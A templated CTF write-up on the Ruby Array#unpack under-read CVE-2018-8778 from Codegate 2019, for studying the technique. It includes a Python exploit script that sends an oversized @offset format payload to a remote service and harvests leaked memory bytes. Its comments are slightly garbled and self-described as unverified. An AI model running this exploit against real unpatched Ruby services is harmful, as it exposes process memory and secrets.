# CTF Misc - Advanced Encodings & Specialized Formats - Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3EBA564291FD6A76`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/encodings-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/encodings-advanced.md#ruby-arrayunpack-buffer-under-read-cve-2018-8778-codegate-2019
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A Ruby service calls String#unpack (or Array#pack) with an attacker-controlled format string. On pre-2.5.1 Ruby, oversized @N offsets are compared with signed integers, so a huge N wraps to a negative pointer offset — unpack then reads bytes from memory *before* the string's buffer and emits them as integers. Combined with the common bug of putting user input inside the format (e.g. input.unpack("C*#{input}.length")), you get an arbitrary memory dump primitive.

## Concept

Apply the documented Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019) technique when a challenge shows the same pattern.

## Objective

Apply the documented Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- A Ruby service calls String#unpack (or Array#pack) with an attacker-controlled format string. On pre-2.5.1 Ruby, oversized @N offsets are compared with signed integers, so a huge N
- Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019)

## Tools

python

## Phases

### analysis: Recognize Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019)

A Ruby service calls String#unpack (or Array#pack) with an attacker-controlled format string. On pre-2.5.1 Ruby, oversized @N offsets are compared with signed integers, so a huge N wraps to a negative pointer offset — unpack then reads bytes from memory *before* the string's buffer and emits them as integers. Combined with the common bug of putting user input inside the format (e.g. input.unpack("C*#{input}.length")), you get an arbitrary memory dump primitive.

### exploitation: Ruby Array#unpack Buffer Under-Read CVE-2018-8778 (Codegate 2019)

Apply the documented ruby array#unpack buffer under-read cve-2018-8778 (codegate 2019) technique with challenge-specific parameters and inspect the result.

```python
# Remote Ruby server evaluates: input.unpack("C*#{input}.length")
# Supplying "@HUGECHUNK1200000" as input builds format "C*@HUGECHUNK1200000.length"
# which unpack parses as: @ C -> read  bytes from far offset.
import socket
payload = b'@18446744073708351616C1200000\n1\n'   # 2**64 - 0x1C0000
s = socket.create_connection(('target', 12137))
s.sendall(payload)
data = b''
while True:
    chunk = s.recv(4096)
    if not chunk:
        break
    data += chunk

# Each emitted line is one int (byte value from leaked memory)
import string
out = ''.join(
    chr(int(line)) for line in data.decode(errors='ignore').splitlines()
    if line.strip().isdigit() and chr(int(line)) in string.printable
)
import re
print(re.findall(r'FLAG\{[^}]*\}', out))
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/encodings-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/encodings-advanced.md#ruby-arrayunpack-buffer-under-read-cve-2018-8778-codegate-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
